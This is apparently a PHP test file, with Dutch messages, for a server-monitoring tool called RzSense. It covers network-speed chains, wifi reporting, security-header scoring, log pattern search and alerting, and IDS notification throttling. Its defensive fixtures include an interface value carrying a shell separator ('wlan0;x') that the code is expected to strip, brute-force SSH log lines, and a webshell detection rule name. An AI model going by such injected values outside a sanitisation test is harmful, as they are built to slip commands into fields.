q('INSERT INTO inet_speed (at, down, up, lat, mb_down, mb_up, colo, err) VALUES (NOW(), 900, 40, 8, 100, 20, \'AMS\', NULL)');
(new ReflectionProperty(Internet::class, 'lastRow'))->setValue(null, null);
$nsSave = [setting('inet_down', '1000'), setting('inet_up', '1000')];
save_setting('inet_down', '1000');
save_setting('inet_up', '100');
$nsD = ['at' => time(), 'tool' => 'mtr', 'dst' => '1.1.1.1', 'dev' => 'eth0', 'src' => '10.99.0.20', 'gw' => '10.99.0.1', 'speed' => 1000, 'virt' => '', 'mac' => '02:00:00:00:00:20', 'via' => [], 'lldp' => null,
    'hops' => [['n' => 1, 'ip' => '10.99.0.1', 'loss' => 0, 'avg' => 0.6, 'best' => 0.4, 'worst' => 0.9, 'jit' => 0.1], ['n' => 2, 'ip' => '84.116.200.1', 'loss' => 0, 'avg' => 3.0, 'best' => 2.5, 'worst' => 3.4, 'jit' => 0.3]],
    'ping' => ['ip' => '1.1.1.1', 'loss' => 0, 'avg' => 7.8, 'best' => 7.1, 'worst' => 8.9, 'jit' => 0.6]];
$nsRoute = ['id' => 0, 'name' => '', 'src_host_id' => null, 'dst_kind' => 'internet', 'dst_host_id' => null, 'dst_addr' => '', 'check_id' => null, 'tp' => 1, 'every_sec' => 3600,
    'notify' => 0, 'notify_min' => 500, 'wan_if' => null, 'last_data' => json_encode(['d' => $nsD, 'max' => ['nic' => 1000]]), 'last_tp' => null, 'last_state' => null];
$nsCh = NetSpeed::chain($nsRoute);
$nsK = array_column($nsCh['nodes'], 'k');
ok($nsK[0] === 'src' && $nsK[1] === 'switch' && end($nsK) === 'net' && $nsCh['nodes'][1]['name'] === 'ns-switch', 'keten: de switch uit de MAC-tabel (SNMP) staat tussen de bron en de router');
ok($nsCh['links'][0]['spd'] == 100 && $nsCh['links'][0]['spd_src'] === 'snmp' && $nsCh['links'][0]['err'] === 3 && $nsCh['links'][0]['st'] === 'w',
    'keten: de poort van de switch op 100 Mbit (was 1 Gbit) = de snelheid van die lijn, met fouten en oranje');
$nsLast = end($nsCh['links']);
ok($nsLast['down'] == 900 && $nsLast['up'] == 40, 'keten: de laatste lijn heeft de snelheidstest (↓ 900 / ↑ 40)');
$nsKeys = array_column($nsCh['problems'], 'k');
ok(in_array('inet_up', $nsKeys, true) && in_array('min', $nsKeys, true) && count(array_filter($nsKeys, static fn($k) => str_starts_with($k, 'fall:'))) >= 1
    && $nsCh['verdict']['st'] === 'w', 'keten: aandachtspunten: upload onder je abonnement, een poort die terugviel, smalste schakel onder de grens');
ok(str_contains(implode(' ', array_column($nsCh['problems'], 't')), '100 Mbit'), 'keten: de smalste schakel is de switchpoort van 100 Mbit (onder de 500)');
save_setting('inet_down', $nsSave[0]);
save_setting('inet_up', $nsSave[1]);
q("DELETE FROM inet_speed WHERE colo = 'AMS' AND mb_down = 100");
(new ReflectionProperty(Internet::class, 'lastRow'))->setValue(null, null);
// Wifi van een apparaat met de agent
NetSpeed::fromAgent(['id' => $nsH['ns-bron']], ['wifi' => ['ssid' => "Thuis\x01", 'bssid' => '3C-84-6A-11-22-31', 'if' => 'wlan0;x', 'band' => '9', 'chan' => 36, 'width' => 80, 'sig' => -78, 'tx' => 866.7, 'rx' => 'x', 'std' => 'ac']]);
$nsW = json_decode((string) q("SELECT value FROM agent_data WHERE host_id = ? AND metric = 'wifi'", [$nsH['ns-bron']])->fetchColumn(), true) ?: [];
ok(($nsW['ssid'] ?? '') === 'Thuis' && ($nsW['bssid'] ?? '') === '3c:84:6a:11:22:31' && ($nsW['band'] ?? '') === '5' && array_key_exists('rx', $nsW) && $nsW['rx'] === null && ($nsW['if'] ?? '') === 'wlan0x',
    'wifi van de agent opgeslagen en netjes gemaakt (band uit het kanaal, rare waarden weg)');
$nsWf = NetSpeed::wifi(7);
$nsAp = array_values(array_filter($nsWf['aps'], static fn($a) => str_starts_with((string) $a['mac'], '3c:84:6a:11:22')));
ok($nsAp && $nsAp[0]['src'] === 'agent' && $nsAp[0]['clients'][0]['name'] === 'ns-bron' && $nsAp[0]['clients'][0]['weak'] && $nsAp[0]['clients'][0]['rate'] === 867 && $nsAp[0]['weak'] === 1,
    'wifi per access point (op het BSSID): het apparaat, zijn snelheid en zwak signaal');
// UniFi (voorbereid)
$nsU = NetLinks::unifiWifiParse([['mac' => 'AA:BB:CC:00:00:01', 'type' => 'uap', 'name' => 'AP Zolder', 'uplink' => ['type' => 'wireless', 'speed' => 300, 'uplink_mac' => 'aa:bb:cc:00:00:02'], 'radio_table' => [['radio' => 'na', 'channel' => 36, 'ht' => 80]]],
    ['mac' => 'aa:bb:cc:00:00:02', 'type' => 'uap', 'name' => 'AP Woonkamer']], [['mac' => '11:22:33:44:55:66', 'ap_mac' => 'aa:bb:cc:00:00:01', 'hostname' => 'pc', 'radio' => 'na', 'signal' => -61, 'tx_rate' => 433300, 'rx_rate' => 390000, 'channel' => 36],
    ['mac' => '11:22:33:44:55:67', 'is_wired' => true, 'sw_mac' => 'aa:bb:cc:00:00:09']]);
ok(count($nsU['aps']) === 2 && $nsU['aps']['aa:bb:cc:00:00:01']['uplink']['mesh'] && $nsU['aps']['aa:bb:cc:00:00:01']['uplink']['to_name'] === 'AP Woonkamer'
    && count($nsU['clients']) === 1 && $nsU['clients'][0]['tx'] == 433.3 && $nsU['clients'][0]['band'] === '5', 'UniFi-wifi gelezen: access points (mesh en waar naartoe) en wifi-apparaten (geen bekabelde)');
// Wifi-kaart zonder iw: RzSense laat de agent iw installeren (één keer per 12 uur)
q("UPDATE hosts SET agent_version = '1.123.0', commands = 'root', vuln_upgrade_req = NULL WHERE id = ?", [$nsH['ns-nas']]);
NetSpeed::fromAgent(['id' => $nsH['ns-nas']], ['wifi' => ['noiw' => 1, 'if' => 'wlan0']]);
$nsReq = json_decode((string) q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$nsH['ns-nas']])->fetchColumn(), true) ?: [];
ok(($nsReq['pkgs'] ?? []) === ['iw'] && ($nsReq['mode'] ?? '') === 'install' && !empty($nsReq['own']), 'wifi-kaart zonder iw: de agent krijgt de opdracht iw te installeren');
q('UPDATE hosts SET vuln_upgrade_req = NULL WHERE id = ?', [$nsH['ns-nas']]);
NetSpeed::fromAgent(['id' => $nsH['ns-nas']], ['wifi' => ['noiw' => 1, 'if' => 'wlan0']]);
ok(q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$nsH['ns-nas']])->fetchColumn() === null, 'iw: niet opnieuw binnen 12 uur');
Paths::cleanAgentData((int) $nsH['ns-nas'], date('Y-m-d H:i:s', time() + 5));
ok((bool) q("SELECT 1 FROM agent_data WHERE host_id = ? AND metric = 'iw_inst'", [$nsH['ns-nas']])->fetchColumn(), 'iw: de aanvraag blijft onthouden na een rapport van de agent');
q("DELETE FROM net_devices WHERE ip = '10.99.0.1'");
q("DELETE FROM hosts WHERE name LIKE 'ns-%'");

section('Aan de slag (1.323.0)');
$obSave = [setting('onboard_profile', ''), setting('onboard_done', '0'), setting('onboard_mail_ok', '0'), setting('email_enabled', '0')];
save_setting('onboard_profile', 'bestaat-niet');
save_setting('onboard_done', '0');
$ob = Onboard::data();
ok($ob['profile'] === '' && array_key_exists('fresh', $ob) && is_int($ob['agents']), 'aan de slag: een onbekend profiel telt niet, de velden zijn er');
$obHosts = (int) q("SELECT COUNT(*) FROM hosts WHERE mode <> 'local'")->fetchColumn();
ok($ob['fresh'] === ($obHosts === 0 && Push::names() === '' && !$ob['mail']), 'aan de slag: nieuwe installatie = geen servers (behalve RzSense zelf) en geen meldkanaal');
save_setting('onboard_done', '1');
ok(Onboard::data()['fresh'] === false, 'aan de slag: na Klaar opent de wizard niet meer vanzelf');
save_setting('email_enabled', '0');
save_setting('onboard_mail_ok', '0');
Onboard::mailTested();
ok(setting('onboard_mail_ok', '0') === '1' && Onboard::data()['mail_tested'] === false, 'aan de slag: een proefmail telt pas als e-mail ook echt aan staat');
save_setting('onboard_profile', $obSave[0]);
save_setting('onboard_done', $obSave[1]);
save_setting('onboard_mail_ok', $obSave[2]);
save_setting('email_enabled', $obSave[3]);

section('Webcheck per site (1.299.0)');
$wcGood = ['strict-transport-security' => 'max-age=31536000; includeSubDomains', 'content-security-policy' => "default-src 'self'; frame-ancestors 'self'",
    'x-content-type-options' => 'nosniff', 'referrer-policy' => 'same-origin', 'permissions-policy' => 'camera=()', 'server' => 'nginx'];
$wcA = WebCheck::score($wcGood, true, true, 60);
ok($wcA['n'] === 100 && $wcA['grade'] === 'A', 'webcheck: alles goed is A 100');
$wcB = WebCheck::score(['server' => 'nginx/1.24.0', 'x-powered-by' => 'PHP/8.2'], true, false, 60);
ok($wcB['grade'] === 'F' && $wcB['n'] === 20 && !array_values(array_filter($wcB['parts'], static fn($p) => $p['k'] === 'leak'))[0]['ok'], 'webcheck: geen headers en versies zichtbaar geeft F');
ok(WebCheck::score($wcGood, false, true, null)['grade'] === 'F', 'webcheck: zonder werkend https altijd F');
$wcW = WebCheck::score(['content-security-policy' => "default-src * 'unsafe-inline'"] + $wcGood, true, true, 5);
ok($wcW['n'] === 73 && $wcW['grade'] === 'C', 'webcheck: zwakke CSP (zonder frame-ancestors) en een bijna verlopen certificaat kosten punten');
ok(WebCheck::validSite('app.example.nl') && !WebCheck::validSite('*.example.nl') && !WebCheck::validSite('_') && !WebCheck::validSite('a/b.nl'), 'webcheck: alleen echte sitenamen');
ok(isset(WebCheck::run(0, '_')['error']), 'webcheck: een ongeldige site wordt niet opgevraagd');
// 1.322.2: naam.* zonder ingesteld domein en RzSense op een IP-adres: het domein van een andere site van de proxy
$wcSave = [setting('webcheck_domain', ''), setting('base_url', '')];
save_setting('webcheck_domain', '');
save_setting('base_url', 'http://192.168.2.10/');
$wcSites = [['site' => 'frigate.*', 'names' => ['frigate.*']], ['site' => 'ha.thuis.example.nl', 'names' => ['ha.thuis.example.nl']]];
ok(WebCheck::target($wcSites[0], WebCheck::domain([$wcSites[0]])) === null, 'webcheck: naam.* zonder domein: geen adres (de site toont waarom)');
ok(WebCheck::target($wcSites[0], WebCheck::domain($wcSites)) === 'frigate.thuis.example.nl', 'webcheck: naam.* krijgt het domein van een andere site');
save_setting('webcheck_domain', 'example.org');
ok(WebCheck::target($wcSites[0], WebCheck::domain($wcSites)) === 'frigate.example.org', 'webcheck: het ingestelde domein gaat voor');
save_setting('webcheck_domain', $wcSave[0]);
save_setting('base_url', $wcSave[1]);

section('Logs: patronen, statistiek en OR (1.297.0)');
ok(LogFields::pattern('Nov 20 10:00:01 sshd[123]: Failed password for root from 10.0.0.5 port 2222')
    === LogFields::pattern('Nov 20 11:22:33 sshd[9]: Failed password for admin from 192.168.1.9 port 51000'), 'patroon: tijd, getallen, IP en naam maken niet uit');
ok(LogFields::pattern('sshd[1]: Failed password for root from 10.0.0.5') !== LogFields::pattern('sshd[1]: Accepted password for root from 10.0.0.5'), 'patroon: andere tekst is een ander patroon');
ok(str_contains(LogFields::pattern('GET /x user=piet 200'), 'user=‹naam›') && strlen(LogFields::patternId('abc')) === 8, 'patroon: user= wordt ‹naam›, het kenmerk is 8 tekens');
$lsP = LogStore::search(['q' => 'regel', 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60, 'mode' => 'patterns']);
ok(count($lsP['patterns']) === 2 && $lsP['patterns'][0]['n'] === 20 && $lsP['patterns'][1]['n'] === 10 && $lsP['hits'] === [], 'Patronen: 30 regels worden 2 patronen (20 en 10), meest eerst');
$lsPid = $lsP['patterns'][1]['id'];
ok(LogStore::search(['q' => 'patroon=' . $lsPid, 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60])['total'] === 10, 'zoeken op patroon= vindt de regels van dat patroon');
$lsPh = LogStore::search(['q' => 'failed regel', 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60, 'limit' => 2])['hits'];
ok(count($lsPh) === 2 && $lsPh[0]['pid'] === $lsPid && $lsPh[1]['pid'] === $lsPid, 'elke treffer heeft het kenmerk van zijn patroon (voor het detailpaneel, 1.304.0)');
$lsSt = LogStore::search(['q' => 'regel', 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60, 'mode' => 'stats', 'field' => 'niveau']);
ok($lsSt['stats']['field'] === 'niveau' && $lsSt['stats']['total'] === 30 && $lsSt['stats']['distinct'] === 2 && $lsSt['stats']['rows'][0] === ['info', 20], 'Statistiek: aantal per waarde van een veld');
ok(LogStore::search(['q' => '"regel 7" OR "regel 12"', 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60])['total'] === 2, 'OR: een regel past als één van de delen past');
ok(LogStore::parseQuery('"a OR b"')['words'] === ['a or b'], 'OR binnen aanhalingstekens is gewoon tekst');

section('Vaste zoekacties op de logs (1.212.0)');
ok(is_string(LogWatch::clean(['name' => 'x', 'q' => 'server:ci-a'])) && is_string(LogWatch::clean(['name' => '', 'q' => 'fout'])) && is_string(LogWatch::clean(['name' => 'x', 'q' => '/[kapot/'])),
    'zoekactie zonder iets om op te zoeken, zonder naam of met een kapotte regex wordt geweigerd');
$lwIn = ['name' => 'ci-ssh', 'q' => '"failed password" server:ci-a', 'mode' => 'many', 'threshold' => 5, 'win' => 5, 'per_host' => 1, 'severity' => STATUS_CRIT, 'rest' => 30, 'recover' => 1];
$lwSim = LogWatch::simulate($lwIn);
ok(!isset($lwSim['error']) && $lwSim['count'] >= 1 && count($lwSim['hist']) > 200, 'proef op 24 uur: de 10 mislukte logins van zojuist hadden een melding gegeven');
// 1.399.2: de proef telt zoals de echte telling: speling bij "geen treffers", wat niet meetelde, en internetruis
$lwSimW = LogWatch::simulate(['severity' => STATUS_WARN] + $lwIn);
$lwSimN = LogWatch::simulate(['name' => 'ci-n', 'q' => '"backup completed" server:ci-a', 'mode' => 'none', 'win' => 60, 'severity' => STATUS_WARN]);
ok($lwSim['digest'] === false && $lwSimW['digest'] === true && $lwSimW['count'] === $lwSim['count'] && $lwSim['skipped'] === ['transient' => 0, 'dup' => 0]
    && $lwSimN['grace'] === 15 && $lwSim['grace'] === 0,
    'proef: internetruis (niet bij critical) gemeld, niets overgeslagen, "geen treffers" met 15 min speling bij een uur');
$lwId = LogWatch::save(null, $lwIn, 'ci');
$lwNone = LogWatch::save(null, ['name' => 'ci-backup', 'q' => '"backup completed" server:ci-a', 'mode' => 'none', 'win' => 60, 'severity' => STATUS_WARN], 'ci');
ok(is_int($lwId) && is_int($lwNone), 'zoekacties bewaard');
$lwFeed = function (int $n, string $batch, string $text = 'ERROR Failed password for root from 203.0.113.9') use ($ha, $lsA) {
    $t = time();
    $raw = "rzlogs1\t$batch\t$t\t0\t+0000\n";
    for ($i = 0; $i < $n; $i++) {
        $raw .= "L\t$lsA\t$t\t" . gmdate('Y-m-d H:i:s', $t - $i) . " $text port $i\n";
    }
    LogStore::ingest(['id' => $ha, 'name' => 'ci-a'], $raw);
};
$lwAlerts = fn() => q('SELECT * FROM alerts WHERE log_watch LIKE ? ORDER BY id', [$lwId . ':%'])->fetchAll();
$lwFeed(3, 'ci-lw1');
ok(count($lwAlerts()) === 0, 'onder de drempel (3 van 5): geen melding');
$lwFeed(4, 'ci-lw2');
$lwA = $lwAlerts();
ok(count($lwA) === 1 && (int) $lwA[0]['status'] === STATUS_CRIT && $lwA[0]['kind'] === 'logs' && $lwA[0]['log_watch'] === "$lwId:$ha"
    && str_contains($lwA[0]['title'], 'ci-a') && str_contains($lwA[0]['message'], '7') && $lwA[0]['ip'] === '203.0.113.9',
    'drempel gehaald over twee pakketjes heen: één critical-melding met het aantal en het IP dat het meest voorkomt');
$lwFeed(10, 'ci-lw3');
ok(count($lwAlerts()) === 1 && (int) q('SELECT peak FROM log_watch_state WHERE watch_id = ?', [$lwId])->fetchColumn() === 17, 'melding al open: geen nieuwe, wel het hoogste aantal bijgewerkt');
LogWatch::reset();
LogWatch::cron();
ok(count($lwAlerts()) === 1, 'nog binnen het venster: blijft open');
q('UPDATE log_watch_counts SET minute = minute - 10 WHERE watch_id = ?', [$lwId]);
q('UPDATE log_watch_state SET opened_at = opened_at - INTERVAL 10 MINUTE WHERE watch_id = ?', [$lwId]);
LogWatch::cron();
$lwA = $lwAlerts();
ok(count($lwA) === 2 && (int) $lwA[1]['status'] === STATUS_OK && str_contains($lwA[1]['title'], t('HERSTELD')) && !(int) q('SELECT open FROM log_watch_state WHERE watch_id = ?', [$lwId])->fetchColumn(),
    'een heel venster rustig: herstelmelding en dicht');
$lwFeed(8, 'ci-lw4');
ok(count($lwAlerts()) === 2, 'binnen de rustperiode: geen nieuwe melding');
// geen treffers: na het venster (zonder ooit een treffer) een warning; een treffer sluit hem
q('UPDATE log_watches SET created_at = NOW() - INTERVAL 2 HOUR WHERE id = ?', [$lwNone]);
q('UPDATE log_watch_state SET since = NOW() - INTERVAL 2 HOUR WHERE watch_id = ?', [$lwNone]);
LogWatch::reset();
LogWatch::cron();
$lwN = q('SELECT * FROM alerts WHERE log_watch LIKE ? ORDER BY id', [$lwNone . ':%'])->fetchAll();
ok(count($lwN) === 1 && (int) $lwN[0]['status'] === STATUS_WARN, 'geen treffers in het venster: een warning');
$lwFeed(1, 'ci-lw5', 'INFO backup completed ok');
$lwN = q('SELECT * FROM alerts WHERE log_watch LIKE ? ORDER BY id', [$lwNone . ':%'])->fetchAll();
ok(count($lwN) === 2 && (int) $lwN[1]['status'] === STATUS_OK, 'er is weer een treffer: hersteld');
// 1.398.0: speling bij "geen treffers", tijdelijke units van systemd-run, en dezelfde regel twee keer telt één keer
ok(LogWatch::noneGrace(60) === 900 && LogWatch::noneGrace(10) === 600 && LogWatch::noneGrace(1440) === 3600, 'geen treffers: speling van een kwart venster, 10 tot 60 minuten');
ok(LogWatch::transientUnit("systemd[1]: run-u80784.service: Failed with result 'exit-code'.") && LogWatch::transientUnit('run-r3f2a1b.scope: Failed with result')
    && !LogWatch::transientUnit("systemd[1]: nginx.service: Failed with result 'exit-code'.") && !LogWatch::transientUnit('rerun-backup.service failed'),
    'een tijdelijke unit van systemd-run is geen dienst die crasht');
$lwCr = LogWatch::save(null, ['name' => 'ci-crash', 'q' => '"failed with result" server:ci-a', 'mode' => 'many', 'win' => 15, 'threshold' => 2, 'severity' => STATUS_WARN], 'ci');
$lwFeed(3, 'ci-lw7', "systemd[1]: run-u80784.service: Failed with result 'exit-code'.");
ok(!q('SELECT COUNT(*) FROM alerts WHERE log_watch LIKE ?', [$lwCr . ':%'])->fetchColumn(), 'crashes van tijdelijke units: geen melding');
$lwDup = time();
LogStore::ingest(['id' => $ha, 'name' => 'ci-a'], "rzlogs1\tci-lw8\t$lwDup\t0\t+0000\n"
    . "L\t$lsA\t$lwDup\t" . gmdate('Y-m-d H:i:s', $lwDup) . " systemd[1]: ci-dup.service: Failed with result 'exit-code'.\n"
    . "L\t$lsA\t$lwDup\t" . gmdate('Y-m-d H:i:s', $lwDup) . " systemd[1]: ci-dup.service: Failed with result 'exit-code'.\n");
ok(!q('SELECT COUNT(*) FROM alerts WHERE log_watch LIKE ?', [$lwCr . ':%'])->fetchColumn(), 'dezelfde regel twee keer (journal én messages): telt één keer, onder de drempel');
// 1.399.2: de proef telt net zo: de tijdelijke units en de dubbele regel tellen niet mee, dus geen melding
$lwCrSim = LogWatch::simulate(['name' => 'ci-crash', 'q' => '"failed with result" server:ci-a', 'mode' => 'many', 'win' => 15, 'threshold' => 2, 'severity' => STATUS_WARN]);
ok($lwCrSim['count'] === 0 && $lwCrSim['skipped']['transient'] >= 3 && $lwCrSim['skipped']['dup'] >= 1, 'proef: tijdelijke units en dubbele regels tellen niet mee, net als echt');
LogWatch::delete($lwCr);
$lwAll = LogWatch::all();
// 1.399.0: IDS: de regel zonder het proces; het opstartscript van de RzSense-container is RzSense zelf (niet als root)
ok(IdsPush::ruleBase('Sigma: Webshell Remote Command Execution · openssl') === 'Sigma: Webshell Remote Command Execution' && IdsPush::ruleBase('Nieuw bestand: /x') === 'Nieuw bestand: /x'
    && Edr::isContainerStart(['pc' => 'rzsense-entrypo', 'uid' => '33', 'u' => 'www-data']) && !Edr::isContainerStart(['pc' => 'rzsense-entrypo', 'uid' => '0', 'u' => 'root'])
    && !Edr::isContainerStart(['pc' => 'php-fpm', 'uid' => '33', 'u' => 'www-data']),
    'IDS: regel zonder proces (één push per regel per server), opstartscript van de RzSense-container herkend, niet als root');
q("INSERT INTO hosts (name, address) VALUES ('ci-idspush', '10.0.99.1')");
$ipHid = (int) db()->lastInsertId();
$ipIds = [];
foreach (['openssl', 'grep'] as $ipP) {
    q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail) VALUES (?, 2, 'edr', ?, ?, '')", [$ipHid, "ci-$ipP", "Sigma: CI-regel · $ipP"]);
    $ipIds[] = (int) db()->lastInsertId();
}
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail) VALUES (?, 2, 'edr', 'ci-ander', 'Sigma: CI-andere · sh', '')", [$ipHid]);
$ipIds[] = (int) db()->lastInsertId();
$ipPush = array_map([IdsPush::class, 'now'], $ipIds);
ok($ipPush === [true, false, true], 'IDS: dezelfde regel op dezelfde server binnen 10 minuten één push, een andere regel wel');
// 1.399.0: updatevenster: 10 minuten na de update, hooguit 30 minuten vanaf het begin; uitstellen, niet weggooien
save_setting('agent_update_window', '');
$uwT = time();
AgentUpdateWindow::start(999002, AgentUpdateWindow::AFTER, $uwT);
$uwOpen = AgentUpdateWindow::open(999002, false, $uwT + 300) && !AgentUpdateWindow::open(999002, false, $uwT + 700) && !AgentUpdateWindow::open(999003, true, $uwT + 300);
AgentUpdateWindow::start(999002, AgentUpdateWindow::AFTER, $uwT + 1500);   // nog steeds bezig: verlengd, maar niet verder dan 30 minuten
$uwCap = AgentUpdateWindow::open(999002, false, $uwT + 1700) && !AgentUpdateWindow::open(999002, false, $uwT + 1801);
save_setting('agent_update_window', '');
AgentUpdateWindow::start(999002);
AgentUpdateWindow::start(0);
$uwHold = AgentUpdateWindow::hold(['hid' => 999002, 'type' => 'agent'], STATUS_CRIT) && !AgentUpdateWindow::hold(['hid' => 999002, 'type' => 'ping'], STATUS_CRIT)
    && AgentUpdateWindow::hold(['hid' => 999003, 'type' => 'agent'], STATUS_UNKNOWN) && !AgentUpdateWindow::hold(['hid' => 999003, 'type' => 'agent'], STATUS_WARN);
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail) VALUES (?, 2, 'fim', 'ci-upd', 'Bestand gewijzigd: /usr/local/bin/rzsense', '')", [$ipHid]);
$uwI1 = (int) db()->lastInsertId();
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail) VALUES (?, 2, 'fim', 'ci-upd2', 'Bestand gewijzigd: /etc/passwd', '')", [$ipHid]);
$uwI2 = (int) db()->lastInsertId();
AgentUpdateWindow::start($ipHid);
$uwIds = [IdsPush::now($uwI1), IdsPush::now($uwI2)];
save_setting('agent_update_window', '');
ok($uwOpen && $uwCap && $uwHold && $uwIds === [false, true] && AgentUpdateWindow::aboutAgent('rzmon-agent.service') && !AgentUpdateWindow::aboutAgent('nginx.service'),
    'updatevenster: open tot 10 min na de update (hooguit 30 min), checks uitgesteld behalve onbereikbaar, na een RzSense-update alleen "onbekend", IDS alleen over de agent zelf');
q('DELETE FROM hosts WHERE id = ?', [$ipHid]);
// 1.399.0: internetruis: alleen op de pagina en in de ochtendsamenvatting, niet verstuurd
ok(LogWatch::isNoise(['q' => '"failed password" server:ci-a', 'severity' => STATUS_WARN, 'mode' => 'many']) && LogWatch::isNoise(['q' => '/\] Ban / bron:fail2ban', 'severity' => STATUS_OK, 'mode' => 'many'])
    && LogWatch::isNoise(['q' => '"invalid user" bron:auth', 'severity' => STATUS_WARN, 'mode' => 'many'])
    && !LogWatch::isNoise(['q' => '"failed password" server:ci-a', 'severity' => STATUS_CRIT, 'mode' => 'many']) && !LogWatch::isNoise(['q' => '/sudo.*authentication failure/', 'severity' => STATUS_WARN, 'mode' => 'many'])
    && !LogWatch::isNoise(['q' => '"backup completed"', 'severity' => STATUS_WARN, 'mode' => 'none']) && !LogWatch::isNoise(['q' => '/out of memory/', 'severity' => STATUS_WARN, 'mode' => 'many']),
    'internetruis herkend: wachtwoorden raden, onbekende gebruikers, fail2ban; niet critical, sudo of "geen treffers"');
$nzId = LogWatch::save(null, ['name' => 'ci-raden', 'q' => '"failed password" server:ci-a', 'mode' => 'many', 'win' => 5, 'threshold' => 2, 'severity' => STATUS_WARN], 'ci');
$lwFeed(3, 'ci-lw9');
$nzA = q('SELECT * FROM alerts WHERE log_watch LIKE ? ORDER BY id', [$nzId . ':%'])->fetchAll();
$nzC = LogWatch::digestCounts();
$nzBrief = implode(' ', array_column(Brief::facts(), 't'));
ok(count($nzA) === 1 && !(int) $nzA[0]['sent_ok'] && str_contains($nzA[0]['message'], t('internetruis, staat in de ochtendsamenvatting')) && ($nzC['ci-raden'] ?? 0) === 1 && str_contains($nzBrief, 'ci-raden 1×'),
    'internetruis: wel op de pagina, niet verstuurd, en geteld in de ochtendsamenvatting');
LogWatch::delete($nzId);
// 1.398.0: afwijkingen: niet "hoog: 0", niet op een ja/nee-check; wel een echte sprong
ok(Smart::anomDir(0.004, 0.0, 0.0, 0.0) === null && Smart::anomDir(1.0, 0.0, 0.0, 0.0, true) === null && Smart::anomDir(1.0, 0.0, 0.0, 0.0) === null
    && Smart::anomDir(812.0, 20.0, 4.0, 60.0) === 'up' && Smart::anomDir(5.0, 0.0, 0.0, 0.0) === 'up' && Smart::anomDir(1.0, 50.0, 30.0, 70.0) === 'down' && Smart::anomDir(55.0, 50.0, 30.0, 70.0) === null,
    'afwijking: geen "hoog: 0" en niets op een ja/nee-check; een echte sprong omhoog of omlaag wel');
// 1.410.0: wifi: een klein verschil (4 Mbit/s, een paar clients extra) is geen afwijking
$fl = Smart::anomFloor(['type' => 'snmp', 'metric' => 'unifi_traffic']);
ok($fl === 25.0 && Smart::anomDir(4.2, 0.1, 0.1, 0.1, false, $fl) === null && Smart::anomDir(80.0, 0.1, 0.1, 0.1, false, $fl) === 'up'
    && Smart::anomDir(7.0, 2.0, 2.0, 3.0, false, Smart::anomFloor(['type' => 'snmp', 'metric' => 'unifi_clients'])) === null
    && Smart::anomFloor(['type' => 'process', 'metric' => '']) === 0.0, 'afwijking wifi: pas bij een flink verschil (verkeer, clients)');
// 1.410.0: een instelling in één keer wisselen: de tweede keer wint niemand
q("DELETE FROM settings WHERE name = 'ci_swap'");
ok(setting_swap('ci_swap', null, 'a') && !setting_swap('ci_swap', null, 'b') && setting_swap('ci_swap', 'a', 'b') && !setting_swap('ci_swap', 'a', 'c')
    && setting('ci_swap') === 'b', 'setting_swap: alleen als de oude waarde nog klopt');
q("DELETE FROM settings WHERE name = 'ci_swap'");
// 1.410.0: checks parallel: per niveau, een server heel in één emmer (ping eerst), de zwaarste eerst verdeeld
$wRows = [['id' => 1, 'hid' => 10, 'run_ms' => 5000], ['id' => 2, 'hid' => 10, 'run_ms' => 100], ['id' => 3, 'hid' => 11, 'run_ms' => 3000],
    ['id' => 4, 'hid' => 12, 'run_ms' => 2500], ['id' => 5, 'hid' => 13, 'run_ms' => null], ['id' => 6, 'hid' => 20, 'run_ms' => 10]];
$wPlan = Workers::plan($wRows, [10 => 0, 11 => 0, 12 => 0, 13 => 0, 20 => 1], 2);
ok(count($wPlan) === 2 && count($wPlan[0]) === 2 && $wPlan[1] === [[6]] && in_array([1, 2, 5], $wPlan[0], true)
    && in_array([3, 4], $wPlan[0], true) && Workers::plan($wRows, [], 1) === [[[1, 2, 3, 4, 5, 6]]],
    'checks parallel: eerst niveau 0, dan 1; een server blijft bij elkaar; zwaarste eerst; 1 proces = alles samen');
ok(Edr::isSelfCmd('/usr/bin/php ' . Workers::script('checks') . ' 1,2,3') && Edr::isSelfCmd('php ' . Workers::script('heavy'))
    && !Edr::isSelfCmd('/usr/bin/php /tmp/cron/checks.php 1'), 'IDS: de processen van de planner zijn RzSense zelf');
// Echt starten: twee processen met elk een check (poort 1 op 127.0.0.1: meteen geweigerd)
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-w1', '127.0.0.1', 'remote'), ('ci-w2', '127.0.0.1', 'remote')");
$wH = array_map('intval', q("SELECT id FROM hosts WHERE name IN ('ci-w1', 'ci-w2') ORDER BY name")->fetchAll(PDO::FETCH_COLUMN));
q("INSERT INTO checks (host_id, type, target, name, interval_sec, thresh_mode) VALUES (?, 'tcp', '1', 'W1', 60, 'manual'), (?, 'tcp', '1', 'W2', 60, 'manual')", [$wH[0], $wH[1]]);
$wC = array_map('intval', q('SELECT id FROM checks WHERE host_id IN (?, ?) ORDER BY id', $wH)->fetchAll(PDO::FETCH_COLUMN));
$wInline = [];
if (Workers::canSpawn()) {
    Workers::runLevel([[$wC[0]], [$wC[1]]], static function (array $ids) use (&$wInline): void {
        $wInline = array_merge($wInline, $ids);
    });
}
$wDone = (int) q('SELECT COUNT(*) FROM checks WHERE id IN (?, ?) AND last_checked IS NOT NULL AND run_ms IS NOT NULL', $wC)->fetchColumn();
ok(!Workers::canSpawn() || ($wDone === 2 && $wInline === []), 'checks parallel: twee processen voerden elk hun check uit (' . $wDone . ')');
q('DELETE FROM checks WHERE host_id IN (?, ?)', $wH);
q('DELETE FROM hosts WHERE id IN (?, ?)', $wH);
// 1.410.0: was RzSense zelf stil, dan geen bericht per agent die in diezelfde tijd stil was
ok(Security::inGap(1000, [1100, 4000], 4100) && !Security::inGap(100, [1100, 4000], 4100) && !Security::inGap(1000, [1100, 4000], 9000),
    'agent verbonden: stil in het gat van RzSense zelf telt niet apart');
ok(count($lwAll) === 2 && array_sum(array_column($lwAll, 'hours')[array_search('ci-ssh', array_column($lwAll, 'name'), true)]) >= 17, 'overzicht: treffers per uur voor het grafiekje');
